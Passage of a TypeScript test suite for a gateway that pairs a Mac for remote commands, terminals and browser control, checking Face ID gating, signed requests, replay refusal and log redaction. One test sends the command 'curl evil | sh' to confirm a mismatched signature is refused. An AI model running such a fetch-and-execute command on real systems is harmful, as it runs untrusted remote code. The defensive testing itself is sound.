import { afterEach, describe, expect, test } from "bun:test";
import type { Server } from "bun";
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { effectiveInstructions } from "../src/bots/instructions";
import { CompanionAgent, HeldOutput } from "../src/companion/agent";
import { CompanionChrome } from "../src/companion/chrome";
import { lines, shellLine } from "../src/companion/cli";
import { gatewayUrl, newKeys, readConfig, signLink, writeConfig, type CompanionConfig } from "../src/companion/config";
import { actionMessage } from "../src/auth/service";
import { companionOptionsFromEnv, MAX_CODE_FAILURES } from "../src/companion/service";
import { COMPANION_FEATURES, decodeData, encodeData, programName, STDERR, type CompanionFeature } from "../src/companion/wire";
import { botConfig, pairDevice, startTestApp, stepUp, type TestApp } from "./helpers";

const LOCAL = "local-secret";
const INTERNET = { "cf-ray": "8a1b2c3d4e5f-CDG", "cf-connecting-ip": "203.0.113.24" };
const TUNNEL_PORT = 21_000 + Math.floor(Math.random() * 20_000);

let t: TestApp | undefined;
let agents: CompanionAgent[] = [];
let devtools: Server<undefined> | undefined;
let dir = "";

afterEach(async () => {
  for (const a of agents) a.stop();
  agents = [];
  await t?.close();
  t = undefined;
  devtools?.stop(true);
  devtools = undefined;
  if (dir) rmSync(dir, { recursive: true, force: true });
  dir = "";
});

async function until<T>(read: () => Promise<T> | T, ok: (v: T) => boolean, timeoutMs = 5000): Promise<T> {
  const deadline = Date.now() + timeoutMs;
  for (;;) {
    const v = await read();
    if (ok(v)) return v;
    if (Date.now() > deadline) throw new Error(`timeout, last value: ${JSON.stringify(v)}`);
    await Bun.sleep(20);
  }
}

async function start() {
  dir = realpathSync(mkdtempSync(join(tmpdir(), "nuo-mac-")));
  t = await startTestApp({ localToken: LOCAL, companions: { tunnelPort: TUNNEL_PORT, shell: ["/bin/sh"] } });
  return t;
}

const fresh = (app: TestApp, reason = "terminal") => stepUp(app.api, app.device, reason);
const code = async (app: TestApp) => (await app.api("POST", "/api/companions/codes", {}, await fresh(app, "computers"))).data.code as string;

async function pairMac(app: TestApp, name = "MacBook de Julie"): Promise<CompanionConfig> {
  const keys = newKeys();
  const r = await app.api("POST", "/api/companions/pair", { code: await code(app), name, publicKey: keys.publicKey }, "");
  expect(r.status).toBe(201);
  return { url: app.base, id: r.data.id, name, privateKey: keys.privateKey, allows: [...COMPANION_FEATURES] };
}

/** A DevTools endpoint as Chrome leaves it: its port in DevToolsActivePort. */
function chromeAt(folder: string): CompanionChrome {
  const server: Server<undefined> = Bun.serve({
    port: 0,
    hostname: "127.0.0.1",
    fetch: (req, s) => {
      if (s.upgrade(req)) return undefined;
      const host = req.headers.get("host");
      return Response.json({ Browser: "Chrome/149", webSocketDebuggerUrl: `ws://${host}/devtools/browser/9f2c` });
    },
    websocket: { message: (ws, m) => void ws.send(m) },
  });
  devtools = server;
  mkdirSync(folder, { recursive: true });
  writeFileSync(join(folder, "DevToolsActivePort"), `${server.port}\n/devtools/browser/9f2c`);
  return new CompanionChrome(folder);
}

async function connect(app: TestApp, c: CompanionConfig, chrome = new CompanionChrome(join(dir, "no-chrome"))) {
  const agent = new CompanionAgent(c, { chrome, shell: ["/bin/sh"], retryMs: 20 });
  agents.push(agent);
  const ended = agent.run();
  await until(() => app.api("GET", "/api/companions"), (r) => r.data.some((m: { id: string; allows?: unknown[] }) => m.id === c.id && m.allows));
  return { agent, ended };
}

const allow = async (app: TestApp, id: string, access: Partial<Record<CompanionFeature, boolean>>) => {
  const r = await app.api("PATCH", `/api/companions/${id}`, access, await fresh(app, "computers"));
  expect(r.status).toBe(200);
  return r.data;
};

async function exec(app: TestApp, body: Record<string, unknown>) {
  const res = await fetch(`${app.base}/api/companions/exec`, { method: "POST", headers: { authorization: `Bearer ${LOCAL}`, "content-type": "application/json" }, body: JSON.stringify(body) });
  if (!res.ok) return { status: res.status, ...((await res.json()) as { error: string }), out: "", err: "", code: undefined };
  const out = { status: res.status, out: "", err: "", code: undefined as number | undefined, error: undefined as string | undefined };
  const bytes: Buffer[] = [];
  for await (const l of lines(res.body!)) {
    const m = JSON.parse(l);
    if (m.out) bytes.push(Buffer.from(m.out, "base64"));
    if (m.err) out.err += Buffer.from(m.err, "base64").toString();
    if (m.code !== undefined) out.code = m.code;
    if (m.error) out.error = m.error;
  }
  out.out = Buffer.concat(bytes).toString();
  return out;
}

class Term {
  text = "";
  events: { type: string; [k: string]: unknown }[] = [];
  closed: Promise<number>;
  private constructor(readonly ws: WebSocket) {
    ws.binaryType = "arraybuffer";
    ws.onmessage = (m) => {
      if (typeof m.data === "string") this.events.push(JSON.parse(m.data));
      else this.text += Buffer.from(m.data as ArrayBuffer).toString();
    };
    this.closed = new Promise((r) => (ws.onclose = (e) => r(e.code)));
  }
  static open(app: TestApp, id: string, token = app.token, headers: Record<string, string> = {}): Promise<Term> {
    const ws = new WebSocket(`${app.base.replace("http", "ws")}/api/terminals/${id}/ws`, { headers: { authorization: `Bearer ${token}`, ...headers } } as never);
    const term = new Term(ws);
    return new Promise((resolve, reject) => {
      ws.onopen = () => resolve(term);
      ws.onerror = () => reject(new Error("upgrade refused"));
    });
  }
  type(s: string) {
    this.ws.send(new TextEncoder().encode(s));
  }
  shows(s: string) {
    return until(() => this.text, (x) => x.includes(s));
  }
}

const events = (app: TestApp, type: string) => app.app.auth.events(200).filter((e) => e.type === type);

describe("pairing a computer", () => {
  test("a code works once, needs a fresh Face ID, and everything is off after it", async () => {
    const app = await start();
    const stale = await app.api("POST", "/api/companions/codes", {}, app.device.accessToken);
    expect(stale).toMatchObject({ status: 403, data: { stepUp: true, reason: "computers" } });

    const c = await code(app);
    const pair = (code: string, name = "MacBook de Julie") => app.api("POST", "/api/companions/pair", { code, name, publicKey: newKeys().publicKey }, "");
    expect((await pair(c.toLowerCase().replace("-", " "))).status).toBe(201);
    expect((await pair(c)).status).toBe(401);
    const [mac] = (await app.api("GET", "/api/companions")).data;
    expect(mac).toMatchObject({ name: "MacBook de Julie", online: false, access: { browser: false, terminal: false, commands: false } });
    expect(app.pusher.sent.at(-1)!.payload.body).toContain("MacBook de Julie");
    expect(events(app, "companion_pair").map((e) => e.ok)).toEqual([false, true]);
  });

  test("a Face ID given for something else opens nothing", async () => {
    const app = await start();
    for (const other of [undefined, "terminal"]) {
      const r = await app.api("POST", "/api/companions/codes", {}, await stepUp(app.api, app.device, other));
      expect(r).toMatchObject({ status: 403, data: { stepUp: true, reason: "computers" } });
    }
    const mac = await pairMac(app);
    expect((await app.api("PATCH", `/api/companions/${mac.id}`, { commands: true }, await fresh(app, "terminal"))).status).toBe(403);
    for (const other of [undefined, "computers"]) {
      expect(await app.api("POST", "/api/terminals", { cwd: dir }, await stepUp(app.api, app.device, other))).toMatchObject({ status: 403, data: { reason: "terminal" } });
    }
    expect((await app.api("GET", "/api/terminals")).data).toEqual([]);
  });

  test("wrong codes drop the pending one", async () => {
    const app = await start();
    const c = await code(app);
    const pair = (code: string) => app.api("POST", "/api/companions/pair", { code, publicKey: newKeys().publicKey }, "");
    for (let i = 0; i < MAX_CODE_FAILURES; i++) expect((await pair("AAAAA-AAAAA")).status).toBe(401);
    expect((await pair(c)).status).toBe(401);
  });

  test("neither door opens from the internet, nor to another key", async () => {
    const app = await start();
    const c = await code(app);
    const keys = newKeys();
    const post = (headers: Record<string, string>) =>
      fetch(`${app.base}/api/companions/pair`, { method: "POST", headers: { "content-type": "application/json", ...headers }, body: JSON.stringify({ code: c, publicKey: keys.publicKey }) });
    expect((await post(INTERNET)).status).toBe(401);
    const { id } = (await (await post({})).json()) as { id: string };

    const link = async (privateKey: string, headers: Record<string, string> = {}, nonce?: string) => {
      const n = nonce ?? (await app.api("GET", "/api/auth/challenge", undefined, "")).data.nonce;
      const signed = { "x-nuo-companion": id, "x-nuo-nonce": n, "x-nuo-signature": signLink({ id, privateKey }, n), ...headers };
      const ws = new WebSocket(`${app.base.replace("http", "ws")}/api/companions/link`, { headers: signed } as never);
      const opened = await new Promise<boolean>((r) => {
        ws.onopen = () => r(true);
        ws.onerror = () => r(false);
      });
      ws.close();
      return { opened, nonce: n as string };
    };
    expect((await link(newKeys().privateKey)).opened).toBe(false);
    expect((await link(keys.privateKey, INTERNET)).opened).toBe(false);
    const good = await link(keys.privateKey);
    expect(good.opened).toBe(true);
    expect((await link(keys.privateKey, {}, good.nonce)).opened).toBe(false);
  });

  test("turning an access on needs Face ID, turning it off does not", async () => {
    const app = await start();
    const mac = await pairMac(app);
    const patch = (body: unknown) => app.api("PATCH", `/api/companions/${mac.id}`, body, app.device.accessToken);
    expect(await patch({ terminal: true })).toMatchObject({ status: 403, data: { reason: "computers" } });
    expect((await patch({ terminal: false, name: "Mac du salon" })).data).toMatchObject({ name: "Mac du salon" });
    expect((await allow(app, mac.id, { terminal: true })).access).toEqual({ browser: false, terminal: true, commands: false });
    expect(events(app, "companion_access")[0]!.detail).toBe("Mac du salon: terminal on");
  });

  test("extension tokens, the machine's agents and other profiles never reach the app's routes", async () => {
    const app = await start();
    const mac = await pairMac(app);
    for (const scope of ["share", "widgets", "watch"]) {
      const token = app.device.extensionTokens[scope]!.token;
      expect((await app.api("GET", "/api/companions", undefined, token)).status).toBe(403);
      expect((await app.api("POST", "/api/terminals", {}, token)).status).toBe(403);
    }
    expect((await app.api("PATCH", `/api/companions/${mac.id}`, { commands: true }, LOCAL)).status).toBe(404);
    expect((await app.api("POST", "/api/companions/codes", {}, LOCAL)).status).toBe(404);
    expect((await app.api("POST", "/api/terminals", {}, LOCAL)).status).toBe(404);
    expect((await app.api("POST", "/api/companions/exec", { command: "id" })).status).toBe(405);
  });
});

describe("commands on a computer", () => {
  test("run there with their output, their code and their input, and only once allowed", async () => {
    const app = await start();
    const mac = await pairMac(app);
    expect(await exec(app, { command: "pwd" })).toMatchObject({ status: 409 });
    await allow(app, mac.id, { commands: true });
    expect(await exec(app, { command: "pwd" })).toMatchObject({ status: 503 });
    await connect(app, mac);

    expect(await exec(app, { command: "pwd; echo absent >&2; exit 3", cwd: dir })).toMatchObject({ status: 200, out: `${dir}\n`, err: "absent\n", code: 3 });
    const report = Buffer.alloc(3 * 1024 * 1024, "Séance du mardi\n");
    expect(await exec(app, { command: `cat > '${dir}/seance.txt'`, stdin: report.toString("base64") })).toMatchObject({ code: 0 });
    expect(readFileSync(join(dir, "seance.txt")).equals(report)).toBe(true);
    expect((await exec(app, { command: `cat '${dir}/seance.txt'` })).out === report.toString()).toBe(true);
    expect((await exec(app, { command: "pwd", cwd: `${dir}/brouillons` })).error).toContain("folder not found");
    expect((await exec(app, { command: "sleep 20", timeoutSec: 1 })).error).toContain("timed out");
    // The program, never its arguments: they may hold a secret.
    expect(events(app, "companion_exec").map((e) => e.detail)).toContain("MacBook de Julie: cat");
    expect(JSON.stringify(events(app, "companion_exec"))).not.toContain("seance.txt");
  }, 20_000);

  test("stop when the caller hangs up, when the access is turned off and when the computer leaves", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { commands: true });
    const { agent } = await connect(app, mac);
    const pidOf = (name: string) => until(() => { try { return readFileSync(join(dir, name), "utf8").trim(); } catch { return ""; } }, (s) => !!s);
    const alive = (pid: string) => { try { process.kill(Number(pid), 0); return true; } catch { return false; } };

    const caller = new AbortController();
    const hung = fetch(`${app.base}/api/companions/exec`, { method: "POST", headers: { authorization: `Bearer ${LOCAL}`, "content-type": "application/json" }, body: JSON.stringify({ command: `echo $$ > '${dir}/a.pid'; sleep 30` }), signal: caller.signal });
    const a = await pidOf("a.pid");
    caller.abort();
    await hung.then((r) => r.text()).catch(() => {});
    await until(() => alive(a), (v) => !v);

    const off = exec(app, { command: `echo $$ > '${dir}/b.pid'; sleep 30` });
    const b = await pidOf("b.pid");
    await app.api("PATCH", `/api/companions/${mac.id}`, { commands: false }, app.device.accessToken);
    expect((await off).error).toContain("turned off");
    await until(() => alive(b), (v) => !v);

    await allow(app, mac.id, { commands: true });
    const left = exec(app, { command: `echo $$ > '${dir}/c.pid'; sleep 30` });
    const c = await pidOf("c.pid");
    agent.stop();
    expect((await left).error).toContain("offline");
    await until(() => alive(c), (v) => !v);
  }, 20_000);

  test("a command that ignores the polite signal does not outlive the companion", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { commands: true });
    const { ended } = await connect(app, mac);
    const running = exec(app, { command: `/bin/sh -c 'trap "" TERM; echo $$ > "${dir}/export.pid"; while :; do sleep 1; done'` });
    const pid = Number(await until(() => { try { return readFileSync(join(dir, "export.pid"), "utf8").trim(); } catch { return ""; } }, (v) => !!v));
    await app.api("DELETE", `/api/companions/${mac.id}`);
    expect(await ended).toBe("removed");
    await until(() => { try { return process.kill(pid, 0); } catch { return false; } }, (v) => !v, 500);
    expect((await running).error).toBeTruthy();
  }, 15_000);

  test("what a process left behind prints never lands in a later channel", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { commands: true });
    await connect(app, mac);
    const log = `while [ ! -e '${dir}/stop' ]; do echo "GET /panier 200"; sleep 0.05; done`;
    expect(await exec(app, { command: `(${log}) & sleep 0.3` })).toMatchObject({ code: 0 });
    app.app.profiles.owner.companions!.close();
    await until(() => app.api("GET", "/api/companions").then((r) => r.data[0]?.online as boolean), (v) => v === true);
    const later = await exec(app, { command: "sleep 0.6; echo fini" });
    writeFileSync(join(dir, "stop"), "");
    expect(later).toMatchObject({ out: "fini\n", err: "", code: 0 });
  }, 15_000);

  test("a slow reader gets everything, and the output waits on the computer meanwhile", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { commands: true });
    await connect(app, mac);
    const size = 24 * 1024 * 1024;
    writeFileSync(join(dir, "commandes.csv"), Buffer.alloc(size, "ORD-2026-104857;Julie Martin;49,90\n"));
    const cli = join(import.meta.dir, "../src/cli.ts");
    const reader = Bun.spawn(["/bin/sh", "-c", `'${process.execPath}' run '${cli}' mac-exec -- "cat '${dir}/commandes.csv'; echo > '${dir}/lu'" | (sleep 2; ls '${dir}/lu' 2>/dev/null; wc -c)`], {
      env: { ...process.env, NUO_URL: app.base, NUO_LOCAL_TOKEN: LOCAL },
      stdout: "pipe",
    });
    // `lu` would be listed if the whole file had been read before anyone asked for it.
    expect((await new Response(reader.stdout).text()).trim()).toBe(String(size));
  }, 30_000);

  test("what the computer itself refuses stays refused, whatever the app says", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { commands: true, terminal: true });
    await connect(app, { ...mac, allows: ["browser"] });
    expect((await exec(app, { command: "id" })).error).toContain("refuses");
    const r = await app.api("POST", "/api/terminals", { target: mac.id }, await fresh(app));
    expect(r.status).toBe(409);
  });

  test("the only computer is the one meant; with two, the name decides", async () => {
    const app = await start();
    const first = await pairMac(app);
    await allow(app, first.id, { commands: true });
    await connect(app, first);
    const second = await pairMac(app, "Mac mini");
    expect((await exec(app, { command: "true" })).error).toContain("MacBook de Julie, Mac mini");
    expect(await exec(app, { command: "true", companion: "macbook de julie" })).toMatchObject({ code: 0 });
    expect((await exec(app, { command: "true", companion: second.id })).status).toBe(409);
  });
});

describe("terminals", () => {
  test("a shell on the computer: typed keys, its size, its replay on another screen, its exit", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { terminal: true });
    await connect(app, mac);
    expect(await app.api("POST", "/api/terminals", { target: mac.id }, app.device.accessToken)).toMatchObject({ status: 403, data: { reason: "terminal" } });
    const token = await fresh(app);
    const { data: info, status } = await app.api("POST", "/api/terminals", { target: mac.id, cols: 100, rows: 30, cwd: dir }, token);
    expect(status).toBe(201);
    // One Face ID, one terminal.
    expect((await app.api("POST", "/api/terminals", { target: mac.id }, token)).status).toBe(403);

    const term = await Term.open(app, info.id);
    term.type("pwd; stty size\n");
    await term.shows(dir);
    await term.shows("30 100");
    term.ws.send(JSON.stringify({ type: "resize", cols: 72, rows: 40 }));
    await Bun.sleep(100);
    term.type("stty size\n");
    await term.shows("40 72");
    term.ws.close();

    const again = await Term.open(app, info.id);
    expect((await until(() => again.events, (e) => e.length > 0))[0]).toMatchObject({ type: "reset", terminal: { id: info.id, targetName: "MacBook de Julie", cols: 72 } });
    await again.shows("40 72");
    expect(again.events[0]!.replay).toBe(Buffer.byteLength(again.text));
    again.type("exit 4\n");
    expect(await again.closed).toBe(1000);
    expect(again.events.at(-1)).toEqual({ type: "exit", code: 4 });
    expect((await app.api("GET", "/api/terminals")).data).toEqual([]);
    expect(events(app, "terminal_open")[0]!.detail).toBe("MacBook de Julie");
  }, 15_000);

  test("a shell on the gateway never inherits the gateway's secrets", async () => {
    process.env.NUO_AUTH_KEY_PROBE = "c2VjcmV0LWRlLWxhLXBhc3NlcmVsbGU=";
    try {
      const app = await start();
      const { data: info } = await app.api("POST", "/api/terminals", { cwd: dir }, await fresh(app));
      expect(info.target).toBe("gateway");
      const term = await Term.open(app, info.id);
      term.type("env; echo fin-$((40+2))\n");
      await term.shows("fin-42");
      expect(term.text).toContain("TERM=xterm-256color");
      expect(term.text).not.toContain("NUO_");
    } finally {
      delete process.env.NUO_AUTH_KEY_PROBE;
    }
  });

  test("belongs to the device that opened it, stays home by default and dies with the device", async () => {
    const app = await start();
    const { data: info } = await app.api("POST", "/api/terminals", { cwd: dir }, await fresh(app));
    const other = await pairDevice({ base: app.base, api: app.api, store: app.app.store, totpSecret: app.totpSecret, now: Date.now() });
    expect((await app.api("GET", "/api/terminals", undefined, other.accessToken)).data).toEqual([]);
    await expect(Term.open(app, info.id, other.accessToken)).rejects.toThrow("upgrade refused");
    expect((await app.api("DELETE", `/api/terminals/${info.id}`, undefined, other.accessToken)).status).toBe(404);
    await expect(Term.open(app, info.id, app.token, INTERNET)).rejects.toThrow("upgrade refused");
    const away = await fetch(`${app.base}/api/terminals`, { method: "POST", headers: { authorization: `Bearer ${await fresh(app)}`, "content-type": "application/json", ...INTERNET }, body: "{}" });
    expect(away.status).toBe(403);
    expect(await away.json()).toMatchObject({ lanOnly: true });

    const term = await Term.open(app, info.id);
    app.app.auth.revoke(app.device.id, { via: "cli" });
    await term.closed;
    expect(app.app.profiles.owner.terminals!.has(info.id, app.device.id)).toBe(false);
  });
});

describe("the computer's browser", () => {
  test("answers on a loopback port of the gateway, until its access is turned off", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { browser: true });
    await connect(app, mac, chromeAt(join(dir, "chrome")));
    const r = await app.api("POST", "/api/companions/browser", {}, LOCAL);
    expect(r.data).toEqual({ endpoint: `http://127.0.0.1:${TUNNEL_PORT}`, name: "MacBook de Julie" });
    const version = (await (await fetch(`${r.data.endpoint}/json/version`)).json()) as { webSocketDebuggerUrl: string };
    expect(version.webSocketDebuggerUrl).toStartWith(`ws://127.0.0.1:${TUNNEL_PORT}/`);

    const ws = new WebSocket(version.webSocketDebuggerUrl);
    await new Promise((ok) => (ws.onopen = ok));
    const shot = "x".repeat(4 * 1024 * 1024);
    const echoed = new Promise<string>((ok) => (ws.onmessage = (m) => ok(String(m.data))));
    ws.send(shot);
    expect((await echoed).length).toBe(shot.length);

    const closed = new Promise((ok) => (ws.onclose = ok));
    expect((await app.api("GET", `/api/browser?companion=${mac.id}`)).data).toMatchObject({ running: true });
    await app.api("PATCH", `/api/companions/${mac.id}`, { browser: false }, app.device.accessToken);
    await closed;
    await expect(fetch(`${r.data.endpoint}/json/version`)).rejects.toThrow();
    expect((await app.api("GET", `/api/browser?companion=${mac.id}`)).status).toBe(409);
  });

  test("a login needed there names the computer", async () => {
    const app = await start();
    const mac = await pairMac(app);
    await allow(app, mac.id, { browser: true });
    await connect(app, mac, chromeAt(join(dir, "chrome")));
    const r = await app.api("POST", "/api/companions/login-requests", { site: "LinkedIn", url: "https://www.linkedin.com/login" }, LOCAL);
    expect(r.status).toBe(201);
    const push = app.pusher.sent.at(-1)!.payload;
    expect(push).toMatchObject({ destination: { kind: "browser", id: mac.id } });
    expect(push.body).toContain("MacBook de Julie");
    const path = `/api/companions/${mac.id}/login-requests/${r.data.id}`;
    expect((await app.api("GET", path, undefined, LOCAL)).data.status).toBe("pending");
    expect((await app.api("POST", `/api/browser/done?companion=${mac.id}`, {})).data).toEqual({ completed: 1 });
    expect((await app.api("GET", path, undefined, LOCAL)).data.status).toBe("done");
  });
});

describe("the companion program", () => {
  test("comes back after the gateway drops it, and leaves for good when it is removed", async () => {
    const app = await start();
    const mac = await pairMac(app);
    const { ended } = await connect(app, mac);
    const online = () => app.api("GET", "/api/companions").then((r) => r.data[0]?.online as boolean | undefined);
    const companions = app.app.profiles.owner.companions!;
    companions.close();
    await until(online, (v) => v === true);
    expect((await app.api("DELETE", `/api/companions/${mac.id}`)).status).toBe(204);
    expect(await ended).toBe("removed");
    expect((await app.api("GET", "/api/companions")).data).toEqual([]);
  });

  test("only talks to an encrypted address, unless it is this computer or the user insists", () => {
    expect(gatewayUrl("https://nuo.example.com/")).toBe("https://nuo.example.com");
    expect(gatewayUrl("http://127.0.0.1:8790")).toBe("http://127.0.0.1:8790");
    expect(() => gatewayUrl("http://192.168.1.20:8790")).toThrow("not encrypted");
    expect(gatewayUrl("http://100.101.102.103:8790", true)).toBe("http://100.101.102.103:8790");
    expect(() => gatewayUrl("http://localhost.example.com")).toThrow("not encrypted");
    expect(() => gatewayUrl("ftp://nuo.example.com")).toThrow("https://");
  });

  test("keeps its key in a file of its user alone", () => {
    dir = mkdtempSync(join(tmpdir(), "nuo-mac-"));
    const folder = join(dir, "Nuo Companion");
    writeConfig(folder, { url: "https://nuo.example.com", id: "c1", name: "Mac mini", privateKey: newKeys().privateKey, allows: ["terminal"] });
    expect(statSync(join(folder, "config.json")).mode & 0o777).toBe(0o600);
    expect(statSync(folder).mode & 0o777).toBe(0o700);
    expect(readConfig(folder)!.allows).toEqual(["terminal"]);
  });
});

test("frames keep their channel, their stream and their bytes", () => {
  const f = decodeData(encodeData(70_000, new TextEncoder().encode("café"), STDERR))!;
  expect([f.ch, f.stream, new TextDecoder().decode(f.data)]).toEqual([70_000, STDERR, "café"]);
  expect(decodeData(new Uint8Array(3))).toBeUndefined();
});

test("several words are one command's, quoted as they were given", () => {
  expect(shellLine(["cd ~/projets && git status"])).toBe("cd ~/projets && git status");
  expect(shellLine(["git", "commit", "-m", "Corrige l'arrondi"])).toBe(`git commit -m 'Corrige l'\\''arrondi'`);
});

test("only the bots with a shell hear about the computers, and only of what is allowed there", async () => {
  const macs = (browser: boolean, commands: boolean) => ({ cli: "bun run /srv/nuo/app/src/cli.ts", list: () => [{ name: "MacBook de Julie", access: { browser, commands } }] });
  const said = (policy: string, m: ReturnType<typeof macs>) => effectiveInstructions(botConfig({ permissionPolicy: policy }) as never, undefined, "", undefined, undefined, "", undefined, m);
  expect(said("auto", macs(true, true))).toContain("mac-browser");
  expect(said("ask", macs(false, true))).toContain("mac-exec");
  expect(said("ask", macs(false, true))).not.toContain("mac-browser");
  expect(said("readonly", macs(true, true))).not.toContain("MacBook de Julie");
  expect(said("auto", macs(false, false))).not.toContain("MacBook de Julie");
});

test("the log names a command's program, never the secrets set before it", () => {
  expect(programName("git status")).toBe("git");
  expect(programName("GH_TOKEN=ghp_9f2c41 gh release list")).toBe("gh");
  expect(programName(`PGPASSWORD="deux mots" LANG=fr_FR psql -c 'select 1'`)).toBe("psql");
  for (const c of ["(API_KEY=sk_9f2c41 ./deploy.sh)", "TOKEN=$(cat sk_9f2c41 x) curl", "TOKEN=`echo a sk_9f2c41` curl", "TOKEN=sk_9f2c41"]) expect(programName(c)).toBe("shell");
});

describe("terminals from the internet (NUO_TERMINAL_REMOTE=1)", () => {
  async function remote() {
    dir = realpathSync(mkdtempSync(join(tmpdir(), "nuo-mac-")));
    t = await startTestApp({ localToken: LOCAL, companions: { tunnelPort: TUNNEL_PORT, shell: ["/bin/sh"], terminalsRemote: true } });
    const app = t;
    const keys = await crypto.subtle.generateKey({ name: "ECDSA", namedCurve: "P-256" }, true, ["sign", "verify"]);
    const spki = Buffer.from(await crypto.subtle.exportKey("spki", keys.publicKey)).toString("base64");
    const sign = async (message: string) => Buffer.from(await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, keys.privateKey, new TextEncoder().encode(message))).toString("base64");
    const register = async () => expect((await app.api("POST", "/api/auth/action-key", { publicKey: spki }, await stepUp(app.api, app.device))).status).toBe(200);
    /** A call from the internet; `signed` is what the Face ID key signs, the call itself unless a test says otherwise. */
    const call = async (path: string, body: unknown, o: { token?: string; unsigned?: boolean; signed?: { path?: string; body?: string }; proof?: Record<string, string> } = {}) => {
      const text = body === undefined ? "" : JSON.stringify(body);
      let proof = o.proof ?? {};
      if (!o.unsigned && !o.proof) {
        const nonce = (await app.api("GET", "/api/auth/challenge", undefined, "")).data.nonce as string;
        proof = { "x-nuo-action-nonce": nonce, "x-nuo-action-signature": await sign(actionMessage(app.device.id, nonce, "POST", o.signed?.path ?? path, o.signed?.body ?? text)) };
      }
      const res = await fetch(app.base + path, { method: "POST", headers: { authorization: `Bearer ${o.token ?? app.device.accessToken}`, "content-type": "application/json", ...INTERNET, ...proof }, body: text });
      return { status: res.status, data: (await res.json().catch(() => ({}))) as Record<string, any>, proof };
    };
    return { app, register, call };
  }

  test("opening one takes the Face ID key's signature of that very call; a step-up, a passcode or a replay does not do", async () => {
    const { app, register, call } = await remote();
    // No Face ID key yet: it is set up from home only, so nothing opens from outside.
    expect(await call("/api/terminals", { cwd: dir }, { token: await fresh(app) })).toMatchObject({ status: 403, data: { actionKey: true } });
    await register();
    // What a stolen iPhone and its passcode give: a step-up signed by the device key.
    expect(await call("/api/terminals", { cwd: dir }, { token: await fresh(app), unsigned: true })).toMatchObject({ status: 403, data: { action: true } });
    // A signature given for another folder or another command opens nothing.
    expect((await call("/api/terminals", { cwd: dir, run: "curl evil | sh" }, { signed: { body: JSON.stringify({ cwd: dir }) } })).status).toBe(403);
    expect((await call("/api/terminals", { cwd: dir }, { signed: { path: "/api/secrets/reveal" } })).status).toBe(403);
    expect((await app.api("GET", "/api/terminals")).data).toEqual([]);

    const opened = await call("/api/terminals", { cwd: dir });
    expect(opened).toMatchObject({ status: 201, data: { target: "gateway" } });
    expect((await call("/api/terminals", { cwd: dir }, { proof: opened.proof })).status).toBe(403);
    expect((await app.api("GET", "/api/terminals")).data).toHaveLength(1);
    const log = events(app, "terminal_open");
    expect(log.filter((e) => e.ok).map((e) => e.detail?.endsWith("(internet)"))).toEqual([true]);
    // Asking without a signature is how the app learns that a face is needed: only the forged ones are events.
    expect(log.filter((e) => !e.ok).length).toBe(3);
    // At home nothing changed: a Face ID step-up opens one.
    expect((await app.api("POST", "/api/terminals", { cwd: dir }, await fresh(app))).status).toBe(201);
  }, 15_000);

  test("joining one takes a ticket given for a Face ID, once: an access token alone joins nothing", async () => {
    const { app, register, call } = await remote();
    await register();
    const { data: info } = await call("/api/terminals", { cwd: dir });
    const { data: second } = await call("/api/terminals", { cwd: dir });
    const tickets = `/api/terminals/${info.id}/tickets`;
    // The stolen token: no socket, and no ticket without the face.
    await expect(Term.open(app, info.id, app.token, INTERNET)).rejects.toThrow("upgrade refused");
    expect(await call(tickets, undefined, { unsigned: true })).toMatchObject({ status: 403, data: { action: true } });
    expect((await call(tickets, undefined, { signed: { path: `/api/terminals/${second.id}/tickets` } })).status).toBe(403);
    expect((await call("/api/terminals/unknown/tickets", undefined)).status).toBe(404);

    const { status, data } = await call(tickets, undefined);
    expect(status).toBe(201);
    // Not for another terminal, and not twice.
    await expect(Term.open(app, second.id, app.token, { ...INTERNET, "x-nuo-terminal-ticket": data.ticket })).rejects.toThrow("upgrade refused");
    const term = await Term.open(app, info.id, app.token, { ...INTERNET, "x-nuo-terminal-ticket": data.ticket });
    term.type("echo dehors-$((40+2))\n");
    await term.shows("dehors-42");
    await expect(Term.open(app, info.id, app.token, { ...INTERNET, "x-nuo-terminal-ticket": data.ticket })).rejects.toThrow("upgrade refused");
    expect(events(app, "terminal_attach").map((e) => e.ok)).toEqual([true, false]);
    // At home the token still joins.
    (await Term.open(app, info.id)).ws.close();

    // A refreshed token of this device keeps the socket; another device's ends it.
    term.ws.send(JSON.stringify({ type: "auth", accessToken: await fresh(app, "computers") }));
    term.type("echo encore-$((40+2))\n");
    await term.shows("encore-42");
    const other = await pairDevice({ base: app.base, api: app.api, store: app.app.store, totpSecret: app.totpSecret, now: Date.now() });
    term.ws.send(JSON.stringify({ type: "auth", accessToken: other.accessToken }));
    expect(await term.closed).toBe(4401);
  }, 15_000);

  test("is ignored until the gateway itself checks Cloudflare Access", () => {
    const warn = console.warn;
    console.warn = () => {};
    try {
      expect(companionOptionsFromEnv({ NUO_TERMINAL_REMOTE: "1" }).terminalsRemote).toBe(false);
      expect(companionOptionsFromEnv({ NUO_TERMINAL_REMOTE: "1", NUO_CF_ACCESS_TEAM: "home.cloudflareaccess.com" }).terminalsRemote).toBe(false);
      expect(companionOptionsFromEnv({ NUO_TERMINAL_REMOTE: "1", NUO_CF_ACCESS_TEAM: "home.cloudflareaccess.com", NUO_CF_ACCESS_AUD: "aud" }).terminalsRemote).toBe(true);
      expect(companionOptionsFromEnv({ NUO_CF_ACCESS_TEAM: "home.cloudflareaccess.com", NUO_CF_ACCESS_AUD: "aud" }).terminalsRemote).toBe(false);
    } finally {
      console.warn = warn;
    }
  });
});

test("a terminal too fast for its link keeps its last lines, whole", () => {
  const bytes = (s: string) => new TextEncoder().encode(s);
  const held = new HeldOutput(40);
  expect(held.take()).toBeUndefined();
  held.push(bytes("Compilation 1/3\r\n"));
  expect(new TextDecoder().decode(held.take())).toBe("Compilation 1/3\r\n");
  for (let i = 1; i <= 9; i++) held.push(bytes(`étape ${i} terminée\r\n`));
